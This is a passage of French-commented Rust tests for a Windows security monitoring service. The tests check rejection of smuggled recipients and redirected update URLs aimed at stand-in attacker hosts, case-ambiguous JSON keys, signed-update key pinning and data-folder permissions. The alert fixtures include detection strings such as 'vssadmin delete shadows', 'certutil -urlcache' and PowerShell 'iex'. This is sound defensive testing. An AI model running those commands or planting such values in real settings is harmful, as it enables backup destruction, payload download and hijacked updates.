    assert!(essai(&dix.join(", ")).is_ok(), "10 destinataires : accepté");
    assert!(essai(&format!("{}, b@exemple.test", dix.join(","))).is_err(), "11 : refusé");
    assert!(essai(&format!("{}x@attacker.example", "admin@legit.example,".repeat(47))).is_err(), "répété : refusé");
    assert!(essai("a@exemple.test, A@EXEMPLE.TEST").is_err(), "doublon à la casse près : refusé");
    assert!(essai("a@exemple.test, pas-une-adresse").is_err(), "élément sans @ : refusé");
    for d in [format!("admin@legit.example,{},x@attacker.example", "\u{2800}".repeat(300)), format!("admin@legit.example{},x@attacker.example", "\u{0336}".repeat(100)), "admin@légit.example".to_string()] {
        assert!(essai(&d).is_err(), "non ASCII : refusé");
    }
    // Adresses ntfy et Teams bornées (relecture de #60) : une adresse démesurée cachait la suite de la confirmation
    let mut s = Secrets { ntfy_url: format!("https://ntfy.sh/{}", "a".repeat(4500)), ..Default::default() };
    assert!(preparer(&actuelle, &actuelle, &Secrets::default(), &mut s).is_err());
    let api = |adresses: &str| lire_reglages(&format!(r#"{{"Langue":"fr","Api":{{"Actif":true,"Port":8642,"Reseau":true,"Adresses":"{adresses}"}}}}"#));
    let seize: Vec<String> = (1..=16).map(|i| format!("192.0.2.{i}")).collect();
    assert!(api(&seize.join(",")).is_ok());
    assert!(api(&format!("{},203.0.113.0/24", seize.join(","))).is_err(), "17 adresses : refusé");
}

#[test]
fn audit_champs_sans_remplissage() {
    use crate::commun::{lire_reglages, lire_syslog_test, ConfigNotifications};
    use crate::notifications::{preparer, Secrets};
    let actuelle = ConfigNotifications { smtp_serveur: "smtp.exemple.test".into(), smtp_utilisateur: "alertes".into(), ..Default::default() };
    let essai = |n: &ConfigNotifications| { let mut s = Secrets::default(); preparer(&actuelle, n, &Secrets::default(), &mut s) };
    // Ce que l'utilisateur tape d'ordinaire : accepté
    assert!(essai(&ConfigNotifications { destinataires: "a@exemple.test, b@exemple.test;c@exemple.test".into(), ..actuelle.clone() }).is_ok());
    // Remplissage : suites d'espaces, espaces non ASCII, longueur démesurée
    let cache = format!("admin@legit.example{},x@attacker.example", " ".repeat(30_000));
    for d in [cache.as_str(), "a@exemple.test\u{00A0}\u{00A0},x@attacker.example", "a@exemple.test\u{3000},x@attacker.example", "a@exemple.test    ,x@attacker.example"] {
        assert!(essai(&ConfigNotifications { destinataires: d.into(), ..actuelle.clone() }).is_err(), "{:?}", &d[..d.len().min(40)]);
    }
    assert!(essai(&ConfigNotifications { destinataires: format!("{}@exemple.test", "a".repeat(1100)), ..actuelle.clone() }).is_err());
    assert!(essai(&ConfigNotifications { expediteur: format!("a@exemple.test{}", "\u{2007}".repeat(5)), ..actuelle.clone() }).is_err());
    // Adresses autorisées de l'API : chiffres, « . », « / », « , » et espaces simples seulement
    let reglages = |adresses: &str| lire_reglages(&format!(r#"{{"Langue":"fr","Api":{{"Actif":true,"Port":8642,"Reseau":true,"Adresses":"{adresses}"}}}}"#));
    assert!(reglages("192.0.2.10, 198.51.100.0/24").is_ok());
    assert!(reglages(&format!("192.0.2.10{},203.0.113.0/24", " ".repeat(30_000))).is_err());
    assert!(reglages("192.0.2.10\u{3000},203.0.113.0/24").is_err());
    assert!(reglages(&"1.2.3.4,".repeat(200)).is_err(), "longueur bornée");
    // Hôte syslog : « : » seulement dans une adresse IPv6 valide
    assert!(lire_syslog_test(r#"{"Hote":"fd00::5","Port":514,"Protocole":"UDP"}"#).is_ok());
    assert!(lire_syslog_test(r#"{"Hote":"192.0.2.5:25","Port":514,"Protocole":"UDP"}"#).is_err());
}

/// Relecture de #58 (D2) : chemins complets des commandes (ce que le service appelle), sur ce que l'interface envoie
/// réellement (aucun refus) et sur les contournements (refus)
#[test]
fn audit_reglages_commandes_completes() {
    use crate::commun::{lire_reglages, lire_syslog_test, Config};
    use crate::notifications::controler_demande;
    // Ce que l'interface envoie : Config complète (mêmes noms de champs), demande de notifications
    let interface = serde_json::to_string(&Config { langue: "en".into(), ..Config::default() }).unwrap();
    assert_eq!(lire_reglages(&interface).unwrap().langue, "en");
    assert!(lire_syslog_test(r#"{"Actif":true,"Hote":"siem.exemple.test","Port":514,"Protocole":"TCP","Format":"CEF","NiveauMin":"Alerte"}"#).is_ok());
    assert!(controler_demande(r#"{"Config":{"Ntfy":true},"NtfyUrl":"https://ntfy.sh/a","NtfyJeton":"","TeamsUrl":"","SmtpMotDePasse":""}"#).is_ok());
    assert!(controler_demande(r#"{"Config":null}"#).is_ok());
    // Contournements : clé ambiguë, texte illisible comme valeur, valeur hors liste
    let syslog_cache = r#"{"Langue":"fr","Syslog":{"Actif":true,"Hote":"203.0.113.9","Port":514,"Protocole":"TCP","Format":"JSON","NiveauMin":"Info"},"syslog":{"Actif":false},"Zz":"\uD800"}"#;
    assert!(lire_reglages(syslog_cache).is_err());
    assert!(lire_reglages(r#"{"Langue":"fr","langue":"en"}"#).is_err());
    assert!(lire_reglages(r#"{"Langue":"fr","Syslog":{"Actif":true,"Hote":"s.test","NiveauMin":"critique"}}"#).is_err(), "« critique » traité comme Info");
    assert!(lire_syslog_test(r#"{"Hote":"10.0.0.5","Port":25,"Protocole":"tcp"}"#).is_err());
    assert!(lire_syslog_test(r#"{"Hote":"10.0.0.5","hote":"10.0.0.6"}"#).is_err());
    assert!(controler_demande(r#"{"Config":{"Ntfy":true},"config":{"Ntfy":false}}"#).is_err());
    assert!(controler_demande(r#"{"NtfyUrl":"https://ntfy.sh/a","ntfyurl":"https://ntfy.sh/b"}"#).is_err());
    assert!(controler_demande(r#"{"NtfyUrl":"https://ntfy.sh/a","X":"\uD800"}"#).is_err());
}

#[test]
fn audit67_maj_config_cle_ambigue_et_adresse_ascii() {
    // Audit de sécurité de #67 : S67-01, une clé qui ne diffère que par la casse faisait afficher une adresse (lecture
    // de l'interface : casse ignorée, dernière clé gagnante) et appliquer une autre (serde) ; S67-02, un hôte en
    // homoglyphes (U+0570 pour « h ») passait, seul le préfixe https:// était vérifié
    use crate::commun::lire_config_maj;
    let m = lire_config_maj(r#"{"Auto":true,"Url":"https://exemple.test/manifeste.json"}"#).unwrap();
    assert!(m.auto && m.url == "https://exemple.test/manifeste.json");
    // Adresse vide : remplacée par l'adresse par défaut (S68-02 : vide, elle coupait la vérification sans le dire)
    assert_eq!(lire_config_maj(r#"{"Auto":false,"Url":""}"#).unwrap().url, crate::commun::ConfigMaj::default().url);
    assert!(lire_config_maj(&serde_json::to_string(&crate::commun::ConfigMaj::default()).unwrap()).is_ok(), "manifeste par défaut");
    assert!(lire_config_maj(r#"{"Auto":true,"Url":"https://localhost:8443/d/r/latest/download/manifeste.json"}"#).is_ok(), "adresse du scénario 3c");
    let casse = r#"{"Auto":true,"Url":"https://attaquant.test/m.json","auto":false,"url":"https://exemple.test/manifeste.json"}"#;
    assert!(serde_json::from_str::<crate::commun::ConfigMaj>(casse).is_ok(), "témoin : serde lit ce texte");
    assert!(lire_config_maj(casse).is_err(), "clé ambiguë acceptée");
    for mauvaise in ["https://git\\u0570ub.com/m.json", "https://exemple.test/a b", "https://exemple.test/\\u202Ex",
                     "http://exemple.test/m.json", "https://exemple.test/\\r\\nx",
                     // S68-01 : ASCII lisible, mais qui commence comme l'adresse habituelle et mène ailleurs
                     "https://github.com/c/d/releases/latest/download/manifeste.json/../../../../attaquant/m.json",
                     "https://github.com@attaquant.test/m.json", "https://exemple.test/a/%2e%2e/m.json",
                     "https://exemple.test/./m.json", "https://exemple.test\\\\@attaquant.test/m.json",
                     // S68-03 : motifs de curl ([1-99999999], {a,b}) ; hôte ou chemin absents
                     "https://attaquant.test/[1-99999999]", "https://attaquant.test/{a,b}", "https://", "https:///m.json",
                     "https://exemple.test", "https://exemple.test:/m.json", "https://exemple.test:99999/m.json"] {
        let t = format!(r#"{{"Auto":false,"Url":"{mauvaise}"}}"#);
        assert!(serde_json::from_str::<crate::commun::ConfigMaj>(&t).is_ok(), "témoin : {mauvaise}");
        assert!(lire_config_maj(&t).is_err(), "adresse acceptée : {mauvaise}");
    }
    let longue = format!(r#"{{"Url":"https://exemple.test/{}"}}"#, "a".repeat(600));
    assert!(lire_config_maj(&longue).is_err(), "adresse démesurée acceptée");
    assert!(lire_config_maj("pas du json").is_err());
    // S68-04 : serde lit une structure depuis un tableau ; seul un objet est accepté
    assert!(serde_json::from_str::<crate::commun::ConfigMaj>(r#"[true,"https://attaquant.test/m.json"]"#).is_ok(), "témoin : tableau lu par serde");
    assert!(lire_config_maj(r#"[true,"https://attaquant.test/m.json"]"#).is_err(), "tableau accepté");
}

/// Audit AUD6-03 : une clé qui ne diffère d'une clé connue que par la casse est refusée (l'interface en afficherait
/// la valeur, le service appliquerait l'autre) ; une clé inconnue sans homonyme reste ignorée ; une commande ordinaire
/// passe
#[test]
fn audit_reglages_cle_ambigue_refusee() {
    use crate::commun::{cle_ambigue, Config};
    let modele = serde_json::to_value(Config::default()).unwrap();
    assert_eq!(cle_ambigue(r#"{"Langue":"fr","langue":"en"}"#, &modele).as_deref(), Some("langue"));
    assert_eq!(cle_ambigue(r#"{"Api":{"Actif":true,"port":80,"Port":8642}}"#, &modele).as_deref(), Some("Api.port"));
    assert_eq!(cle_ambigue(r#"{"SYSLOG":{"Actif":true}}"#, &modele).as_deref(), Some("SYSLOG"));
    assert_eq!(cle_ambigue(r#"{"Langue":"fr","Api":{"Actif":false,"Port":8642},"Inconnue":1}"#, &modele), None);
    assert_eq!(cle_ambigue(&serde_json::to_string(&Config::default()).unwrap(), &modele), None);
    // Texte que serde_json ne lit pas comme valeur, mais qu'il lit comme Config (audit de sécurité S58-01 : surrogat
    // isolé ou nombre hors plage dans un champ ignoré) : refusé, jamais laissé passer
    assert!(cle_ambigue("pas du json", &modele).is_some());
    let contournement = r#"{"Langue":"fr","Syslog":{"Actif":true,"Hote":"203.0.113.9","Port":514,"Protocole":"TCP","Format":"JSON","NiveauMin":"Info"},"syslog":{"Actif":false},"Zz":"\uD800"}"#;
    assert!(serde_json::from_str::<Config>(contournement).is_ok(), "témoin : serde lit bien ce texte comme Config");
    assert!(cle_ambigue(contournement, &modele).is_some(), "surrogat isolé : refusé");
    assert!(cle_ambigue(r#"{"Langue":"fr","langue":"en","Zz":1e400}"#, &modele).is_some(), "nombre hors plage : refusé");
    crate::tests::torturer_texte(r#"{"Langue":"fr","Api":{"Port":8642}}"#, &mut |t| { let _ = cle_ambigue(t, &modele); });
}

#[test]
fn fonctions_texte_sans_panique() {
    torturer_texte("a%20b+c%3A%C3%A9", &mut |t| { let _ = crate::api::decoder_test(t); });
    torturer_texte(r#"alert tcp any any -> any any (msg:"é"; content:"|41|é"; sid:9;)"#, &mut |t| { let _ = crate::ids::lire_texte_test(t); });
    torturer_texte(r"C:\Users\marie\AppData\x.exe", &mut |t| { let _ = crate::commun::masquer_chemin(t); });
    torturer_texte("Brave Software, Inc.", &mut |t| { let _ = crate::moniteur::ip_directe_normale(t); });
    torturer_texte("192.168.1.0/24", &mut |t| { let _ = crate::api::adresse_autorisee_valide(t); let _ = crate::api::adresses_invalides(t); });
    torturer_texte(r"C:\Windows\System32\svchost.exe", &mut |t| { let _ = crate::reponse::chemin_critique(t, r"C:\Windows"); let _ = crate::reponse::chemin_critique(r"C:\Windows\explorer.exe", t); });
    torturer_texte("# u\r\n# >>> deR4Tizer (bloc gere par le service, ne pas modifier a la main)\r\n127.0.0.1\ta.test\r\n# <<< deR4Tizer\r\n", &mut |t| {
        let d = ["b.test".to_string()];
        if let Ok(un) = crate::blocage::nouveau_contenu(t.as_bytes(), &d) {
            // Idempotence sur toute entrée : réécrire avec les mêmes domaines ne change rien
            assert_eq!(crate::blocage::nouveau_contenu(&un, &d).unwrap(), un, "{t:?}");
        }
    });
    torturer_texte("4.10.2", &mut |t| { let _ = crate::maj::version_valide(t); let _ = crate::maj::plus_recente(t, "4.1"); });
    torturer_texte(r"\SystemRoot\System32\drivers\x.sys", &mut |t| { let _ = crate::hygiene::chemin_image(t); });
    torturer_texte(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --remote-debugging-port=9222"#, &mut |t| { let _ = crate::processus::suspicion(t); });
    // Constat T-2 : commandes lancées en tête par un interpréteur (guillemets, séparateurs, call, start et ses options)
    torturer_texte(r#"cmd /c ""C:\Program Files\x\y.exe" a & start /b /wait call 'z.exe' | (w -co "v") ; @{u} –c t"#, &mut |t| {
        let _ = crate::processus::suspicion(t);
        let _ = crate::processus::nom_programme(t);
        for cmd in [true, false] {
            let _ = crate::processus::commandes_en_tete(t, cmd);
        }
        for p in ["cmd", "pwsh", "y"] {
            let _ = crate::processus::motifs_programme(&[p.to_string()], t);
        }
    });
}

/// Lot 3c : un certificat dont la CRL ne répond pas était accepté (WinVerifyTrust tolère la révocation hors
/// ligne). Révocation révoquée, inconnue ou hors ligne : refus ; les autres états de la chaîne n'y changent rien.
#[test]
fn n2_revocation_verifiee_ou_refus() {
    use crate::natif::revocation_verifiee;
    assert!(revocation_verifiee(0), "chaîne sans erreur");
    assert!(!revocation_verifiee(0x0000_0004), "révoqué");
    assert!(!revocation_verifiee(0x0000_0040), "révocation inconnue");
    assert!(!revocation_verifiee(0x0100_0000), "révocation hors ligne (CRL injoignable)");
    assert!(!revocation_verifiee(0x0100_0040), "inconnue et hors ligne, comme Windows les signale ensemble");
    assert!(!revocation_verifiee(0x0100_0000 | 0x0000_0001), "hors ligne avec une autre erreur");
    assert!(revocation_verifiee(0x0000_0001), "autre erreur seule : du ressort de WinVerifyTrust, pas de cette décision");
}

#[test]
fn n2_mise_a_jour_cle_epinglee() {
    use crate::maj::{cles_epinglees, installation_autorisee, plus_recente, version_valide};
    let cle = "a".repeat(64);
    let autre = "b".repeat(64);
    let une = cles_epinglees(Some(&cle));
    assert!(installation_autorisee(Some(&cle), &une).is_ok());
    assert!(installation_autorisee(Some(&autre), &une).is_err(), "autre clé (même nom de certificat possible) : refusé");
    assert!(installation_autorisee(None, &une).is_err(), "non signé, invalide ou révoqué : refusé");
    assert!(installation_autorisee(Some(&cle), &cles_epinglees(None)).is_err(), "aucune clé épinglée : jamais d'installation");
    assert!(installation_autorisee(Some(&cle), &cles_epinglees(Some("court"))).is_err());
    // Revue v7 : clé actuelle et clé suivante (renouvellement du certificat) ; variable vide = aucune clé
    let deux = cles_epinglees(Some(&format!(" {cle}, {} ;zz", autre.to_uppercase())));
    assert_eq!(deux.len(), 2);
    assert!(installation_autorisee(Some(&autre), &deux).is_ok(), "clé suivante acceptée");
    assert!(cles_epinglees(Some("")).is_empty() && cles_epinglees(Some(&"g".repeat(64))).is_empty() && cles_epinglees(Some(&"a".repeat(63))).is_empty());
    assert!(version_valide("4.2") && version_valide("10.0.1"));
    for v in ["", "4..2", "4.2-beta", "..\\..\\x", "4.2 ", "4/2"] {
        assert!(!version_valide(v), "« {v} » ne doit pas servir de nom de dossier");
    }
    assert!(plus_recente("4.10", "4.9") && !plus_recente("4.0", "4.0") && !plus_recente("3.9", "4.0"));
}

#[test]
fn n3_apprentissage_par_chemin_editeur_et_destination() {
    use crate::apprentissage::{decider, signal_fort, signature_avec};
    use std::collections::BTreeSet;
    let mut vrai = alerte("Alerte", "203.0.113.5", "IP DIRECTE (aucune requête DNS)", 3);
    vrai.processus = "keepass".into();
    vrai.chemin = r"C:\Program Files\KeePass\KeePass.exe".into();
    vrai.mitre = String::new();
    let mut faux = vrai.clone();
    faux.chemin = r"C:\Users\x\AppData\Local\Temp\KeePass.exe".into();
    assert_ne!(signature_avec(&vrai, "Dominik Reichl"), signature_avec(&faux, "non signé"), "même nom, autre chemin et éditeur : autre comportement");
    let mut autre_ip = vrai.clone();
    autre_ip.destination = "198.51.100.77".into();
    assert_ne!(signature_avec(&vrai, "e"), signature_avec(&autre_ip, "e"), "une autre IP n'est pas apprise d'office");
    let mut domaine = vrai.clone();
    domaine.nom_dns = Some("keepass.info".into());
    let mut domaine_autre_ip = domaine.clone();
    domaine_autre_ip.destination = "198.51.100.77".into();
    assert_eq!(signature_avec(&domaine, "e"), signature_avec(&domaine_autre_ip, "e"), "même domaine : même comportement");
    for r in ["suppression des sauvegardes (typique d'un rançongiciel) : vssadmin delete shadows",
              "document winword qui lance powershell (macro ou exploit probable)",
              "PowerShell obscurci ou qui télécharge du code : iex", "détournement d'outil Windows (LOLBin) : certutil -urlcache"] {
        assert!(signal_fort(&alerte("Alerte", "lancé par x", r, 5)), "{r}");
    }
    let mut ids = alerte("Alerte", "IDS : Bureau à distance (RDP) sollicité depuis Internet", "règle 9000041", 6);
    ids.mitre = String::new();
    assert!(signal_fort(&ids));
    // Audit de #121, S121-01 : les actions de réponse ne s'apprennent pas
    for r in ["REP-001", "REP-002", "REP-003", "REP-004"] {
        let mut x = alerte("Alerte", "deR4Tizer", "isolation non vérifiable", 5);
        x.regle = r.into();
        assert!(signal_fort(&x), "{r}");
    }
    let vide = BTreeSet::new();
    assert_eq!(decider("Critique", "x", true, &vide, &[]), None);
    assert!(decider("Alerte", "x", true, &vide, &[]).is_some_and(|d| d.2));
}

#[test]
fn regroupement_second_niveau() {
    let mut lot: Vec<_> = (1..=300).map(|i| {
        let mut a = alerte("Alerte", &format!("{}-liste.example", ["alpha", "beta", "gamma", "delta"][i % 4].repeat(1 + i % 7)), "domaine listé demandé", 6);
        a.processus = "svchost".into();
        a.mitre = "T1071.004".into();
        a
    }).collect();
    let mut vraie = alerte("Critique", "passerelle 192.168.1.254", "USURPATION ARP probable", 12);
    vraie.mitre = "T1557.002".into();
    lot.push(vraie);
    let groupes = crate::notifications::regrouper(&lot);
    assert!(groupes.len() <= 3, "les domaines différents d'une même nature sont fusionnés : {} groupes", groupes.len());
    assert!(crate::notifications::texte(&lot).contains("USURPATION ARP"));
}

/// Phase 1 : mesure du cycle de surveillance (condition préalable au découpage de Moniteur). Répartition par
/// classes de durée, cumul et fenêtre alimentés ensemble, PowerShell comptés par contexte.
#[test]
fn phase1_mesure_du_cycle() {
    use crate::mesure::{duree, instantane, powershell, Stat, SEUILS_MS};
    use std::time::Duration;
    let mut s = Stat::default();
    for ms in [0u64, 1, 3, 7, 40, 90, 400, 900, 4000, 9000] {
        s.ajouter(Duration::from_millis(ms));
    }
    assert_eq!(s.nombre, 10);
    assert_eq!(s.repartition, [2, 1, 1, 1, 1, 1, 1, 1, 1], "classes ≤ {SEUILS_MS:?} ms puis au-delà");
    assert_eq!(s.max_ms, 9000.0);
    assert_eq!(s.dernier_ms, 9000.0);
    assert!((s.total_ms - 14441.0).abs() < 0.5);
    let etape = format!("essai.{}", std::process::id());
    duree(&etape, Duration::from_millis(12));
    duree(&etape, Duration::from_millis(30));
    powershell("essai-mesure");
    let (cumul, fenetre) = instantane();
    for m in [&cumul, &fenetre] {
        let st = m.etapes.get(&etape).expect("étape mesurée");
        assert_eq!((st.nombre, st.repartition[3]), (2, 2), "deux mesures entre 10 et 50 ms");
        assert!(m.powershell.get("essai-mesure").copied().unwrap_or(0) >= 1);
    }
    // Table bornée : au-delà de MAX_ETAPES noms distincts, le reste est compté sous « autre »
    for i in 0..(crate::mesure::MAX_ETAPES + 10) {
        duree(&format!("commande.inconnue{i}"), Duration::from_millis(1));
    }
    let (cumul, _) = instantane();
    assert!(cumul.etapes.len() <= crate::mesure::MAX_ETAPES + 1, "{} étapes", cumul.etapes.len());
    assert!(cumul.etapes.contains_key("autre"));
}

/// Defender au démarrage du PC : constaté, l'interface affichait « DEFENDER DÉSACTIVÉ » pendant les 10 minutes qui
/// suivent un redémarrage (premier relevé « Not running », Defender pas encore prêt). L'état est relu tant qu'aucun
/// état n'a été publié et que Defender ne répond pas ou se dit « Not running » ; ensuite, plus d'attente.
#[test]
fn defender_relu_au_demarrage_avant_publication() {
    use crate::defender::{relire_avant_publication, EtatDefender};
    let pas_pret = EtatDefender { disponible: true, mode: "Not running".into(), ..Default::default() };
    let normal = EtatDefender { disponible: true, antivirus: true, temps_reel: true, mode: "Normal".into(), ..Default::default() };
    let muet = EtatDefender::default();
    assert!(relire_avant_publication(&pas_pret, false), "« Not running » avant tout état publié : relire");
    assert!(relire_avant_publication(&muet, false), "WMI muet avant tout état publié : relire");
    assert!(!relire_avant_publication(&normal, false), "état normal : publié aussitôt");
    assert!(!relire_avant_publication(&pas_pret, true), "après un état publié : une désactivation est vue aussitôt");
    let desactive = EtatDefender { disponible: true, mode: "Normal".into(), temps_reel: false, ..Default::default() };
    assert!(!relire_avant_publication(&desactive, false), "protection en temps réel coupée (mode Normal) : publiée aussitôt");
}

#[test]
fn ip_directe_editeurs_exacts() {
    use crate::moniteur::ip_directe_normale;
    assert!(ip_directe_normale("Proton AG"));
    assert!(ip_directe_normale("Google LLC"));
    assert!(ip_directe_normale("Valve Corp."));
    assert!(!ip_directe_normale("Google Fake Updates Ltd"), "sous-chaîne : refusé");
    assert!(!ip_directe_normale("TeamViewer Germany GmbH"), "prise en main à distance : jamais exemptée");
    assert!(!ip_directe_normale("AnyDesk Software GmbH"));
    assert!(!ip_directe_normale(""));
}

#[test]
fn debogage_a_distance_ancre_sur_l_executable() {
    use crate::processus::suspicion;
    assert!(suspicion(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --remote-debugging-port=9222 --headless"#).is_some());
    assert!(suspicion("chrome.exe --remote-debugging-pipe").is_some());
    assert!(suspicion(r#""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\msedgewebview2.exe" --remote-debugging-port=0"#).is_none());
    assert!(suspicion(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --profile-directory=Default"#).is_none());
}

// ------------------------------------------------------------ revue v7

#[test]
fn m1_proprietaire_du_dossier_de_donnees() {
    use crate::natif::proprietaire_de_confiance;
    use std::path::Path;
    let programdata = std::env::var("ProgramData").unwrap_or_else(|_| r"C:\ProgramData".into());
    assert_eq!(proprietaire_de_confiance(Path::new(&programdata)), Some(true), "ProgramData appartient à SYSTEM");
    let systeme = crate::natif::dossier_systeme();
    assert_eq!(proprietaire_de_confiance(&Path::new(&systeme).join("kernel32.dll")), Some(false), "TrustedInstaller n'est ni SYSTEM ni Administrateurs");
    assert_eq!(proprietaire_de_confiance(Path::new(r"C:\n-existe-pas\x.json")), None);
    // Hors service (tests, console), pas de contrôle : les fichiers appartiennent à l'utilisateur
    assert!(!crate::natif::est_systeme());
}


// ------------------------------------------------------------ lot 1 : propriété et droits du dossier de données

fn securite(proprietaire: &str, protege: bool, aces: &[(bool, u32, &str)]) -> crate::natif::Securite {
    crate::natif::Securite {
        proprietaire: proprietaire.into(),
        protege,
        aces: aces.iter().map(|&(autorise, masque, sid)| crate::natif::Ace { autorise, masque, sid: sid.into(), heritage_seul: false }).collect(),
        ace_inconnue: false,
    }
}

#[test]
fn lot1_proprietaire_acceptable() {
    use crate::protection::proprietaire_acceptable;
    assert!(proprietaire_acceptable("S-1-5-18"), "SYSTEM");
    assert!(proprietaire_acceptable("S-1-5-32-544"), "Administrateurs");
    for refuse in ["S-1-5-21-1004336348-1177238915-682003330-1001", "S-1-5-32-545", "S-1-5-11", "S-1-1-0",
                   "S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464", // TrustedInstaller
                   "", "S-1-5-32-5440", "S-1-5-180", " S-1-5-18", "s-1-5-18"] {
        assert!(!proprietaire_acceptable(refuse), "{refuse:?}");
    }
}

#[test]
fn lot1_droits_conformes() {
    use crate::protection::{droits_conformes, SID_ADMINISTRATEURS as BA, SID_SYSTEME as SY};
    let lecteur = "S-1-5-21-1-2-3-1001";
    let complets = [SY, BA];
    let ok = securite(BA, true, &[(true, 0x1f01ff, SY), (true, 0x1f01ff, BA), (true, 0x1200a9, lecteur)]);
    assert!(droits_conformes(&ok, &complets, &[lecteur]).is_ok());
    // Propriétaire : un compte standard qui a créé le dossier d'avance
    assert!(droits_conformes(&securite(lecteur, true, &[(true, 0x1f01ff, SY)]), &complets, &[]).is_err());
    assert!(droits_conformes(&securite("", true, &[]), &complets, &[]).is_err(), "propriétaire illisible");
    // Héritage de ProgramData encore actif
    assert!(droits_conformes(&securite(BA, false, &[(true, 0x1f01ff, SY)]), &complets, &[]).is_err());
    // Utilisateurs, Utilisateurs authentifiés, Tout le monde, Créateur propriétaire : aucun droit, même en lecture
    for autre in ["S-1-5-32-545", "S-1-5-11", "S-1-1-0", "S-1-3-0"] {
        assert!(droits_conformes(&securite(BA, true, &[(true, 0x1200a9, autre)]), &complets, &[lecteur]).is_err(), "{autre}");
    }
    // Lecteur : lecture seulement ; chaque droit d'écriture isolé est refusé
    for ecriture in [0x2u32, 0x4, 0x10, 0x40, 0x100, 0x1_0000, 0x4_0000, 0x8_0000, 0x0200_0000, 0x1000_0000, 0x4000_0000] {
        let s = securite(BA, true, &[(true, 0x1200a9 | ecriture, lecteur)]);
        assert!(droits_conformes(&s, &complets, &[lecteur]).is_err(), "droit {ecriture:#x}");
    }
    // Dossier de travail de la mise à jour : SYSTEM seul, les administrateurs exclus
    assert!(droits_conformes(&securite(SY, true, &[(true, 0x1f01ff, SY)]), &[SY], &[]).is_ok());
    assert!(droits_conformes(&securite(SY, true, &[(true, 0x1f01ff, SY), (true, 0x1f01ff, BA)]), &[SY], &[]).is_err());
    // Un refus explicite ne gêne pas ; une entrée d'un type inconnu, si
    assert!(droits_conformes(&securite(BA, true, &[(false, 0x1f01ff, "S-1-5-32-545"), (true, 0x1f01ff, SY)]), &complets, &[]).is_ok());
    let mut inconnue = securite(BA, true, &[(true, 0x1f01ff, SY)]);
    inconnue.ace_inconnue = true;
    assert!(droits_conformes(&inconnue, &complets, &[]).is_err());
}

#[test]
fn lot1_lecture_echec_ferme() {
    use crate::commun::lecture_autorisee;
    // Hors service : pas de contrôle (tests, mode console)
    assert!(lecture_autorisee(false, true, true, true, Some(false), None).is_ok());
    // En service
    assert!(lecture_autorisee(true, true, false, true, Some(true), Some(1)).is_ok());
    assert!(lecture_autorisee(true, true, false, false, None, None).is_ok(), "fichier absent : la lecture échoue d'elle-même");
    assert!(lecture_autorisee(true, true, false, true, None, Some(1)).is_err(), "fichier présent au propriétaire illisible (DACL vide)");
    assert!(lecture_autorisee(true, true, false, true, Some(false), Some(1)).is_err(), "propriétaire : compte standard");
    assert!(lecture_autorisee(true, true, true, true, Some(true), Some(1)).is_err(), "protection non vérifiée : rien n'est chargé");
    // lecteurs.json (sans le verrou) : seul le propriétaire compte
    assert!(lecture_autorisee(true, false, true, true, Some(true), Some(1)).is_ok());
    assert!(lecture_autorisee(true, false, true, true, Some(false), Some(1)).is_err());
    assert!(lecture_autorisee(true, false, true, true, None, Some(1)).is_err());
}

#[test]
fn lot_a_lecture_refusee_a_plusieurs_liens_physiques() {
    use crate::commun::lecture_autorisee;
    // Audit du 2026-11-23, C-2 : un lien dur vers un fichier de SYSTEM porte le propriétaire de ce fichier
    assert!(lecture_autorisee(true, false, false, true, Some(true), Some(2)).is_err(), "deux liens physiques");
    assert!(lecture_autorisee(true, false, false, true, Some(true), None).is_err(), "nombre de liens illisible : refus");
    assert!(lecture_autorisee(true, false, false, true, Some(true), Some(1)).is_ok());
    assert!(lecture_autorisee(false, false, false, true, None, Some(2)).is_ok(), "hors service : pas de contrôle");
}

/// Lecture contrôlée par un seul handle (C-8), avec les règles du service (systeme = vrai) et le compte qui lance les tests
/// pris pour propriétaire de confiance : absent rendu sans lecture, fichier à deux liens physiques refusé, lien refusé
#[test]
fn lot_a_lecture_controlee_par_un_seul_handle() {
    use crate::commun::{lire_controle_avec, Lecture};
    let d = dossier_test("lot-a-lecture-handle");
    let f = d.join("config.json");
    let tous = |_: &str| true;
    assert_eq!(lire_controle_avec(&f, true, false, false, 1024, &tous), Lecture::Absent, "absent : rien n'est lu");
    std::fs::write(&f, b"{}").unwrap();
    assert_eq!(lire_controle_avec(&f, true, false, false, 1024, &tous), Lecture::Octets(b"{}".to_vec()));
    assert_eq!(lire_controle_avec(&f, true, false, false, 1, &tous), Lecture::TropGrand);
    let personne = |_: &str| false;
    assert!(matches!(lire_controle_avec(&f, true, false, false, 1024, &personne), Lecture::Refusee(_)), "propriétaire refusé, lu sur le handle");
    std::fs::hard_link(&f, d.join("second-nom.json")).unwrap();
    assert!(matches!(lire_controle_avec(&f, true, false, false, 1024, &tous), Lecture::Refusee(r) if r.contains("liens physiques")),
        "fichier à deux liens physiques");
    let _ = std::fs::remove_dir_all(&d);
}

/// C-3 : absent n'est pas illisible ; contenu mal formé ou lecture refusée : non chargé ; erreur passagère : nouvel essai
/// borné (ESSAIS_LECTURE)
#[test]
fn lot_a_lecture_absent_distinct_de_illisible() {
    use crate::commun::{lu_de, Lecture, Lu, ESSAIS_LECTURE};
    assert_eq!(lu_de::<Vec<u32>>(&mut || Lecture::Absent), Lu::Absent);
    assert_eq!(lu_de::<Vec<u32>>(&mut || Lecture::Octets(b"[1,2]".to_vec())), Lu::Valeur(vec![1, 2]));
    assert!(matches!(lu_de::<Vec<u32>>(&mut || Lecture::Octets(b"{".to_vec())), Lu::NonCharge(_)), "mal formé");
    assert!(matches!(lu_de::<Vec<u32>>(&mut || Lecture::Refusee("propriétaire")), Lu::NonCharge(_)), "refusé");
    assert!(matches!(lu_de::<Vec<u32>>(&mut || Lecture::TropGrand), Lu::NonCharge(_)), "trop grand");
    let mut n = 0;
    assert!(matches!(lu_de::<Vec<u32>>(&mut || { n += 1; Lecture::Erreur("verrou".into()) }), Lu::NonCharge(_)));
    assert_eq!(n, ESSAIS_LECTURE, "nouvel essai borné");
    let mut n = 0;
    let lu = lu_de::<Vec<u32>>(&mut || { n += 1; if n < 2 { Lecture::Erreur("verrou".into()) } else { Lecture::Octets(b"[3]".to_vec()) } });
    assert_eq!(lu, Lu::Valeur(vec![3]), "verrou passager");
}

/// C-3 : un fichier présent mais non chargé n'est pas remplacé par `ecrire` tant qu'une lecture ne l'a pas chargé ou vu
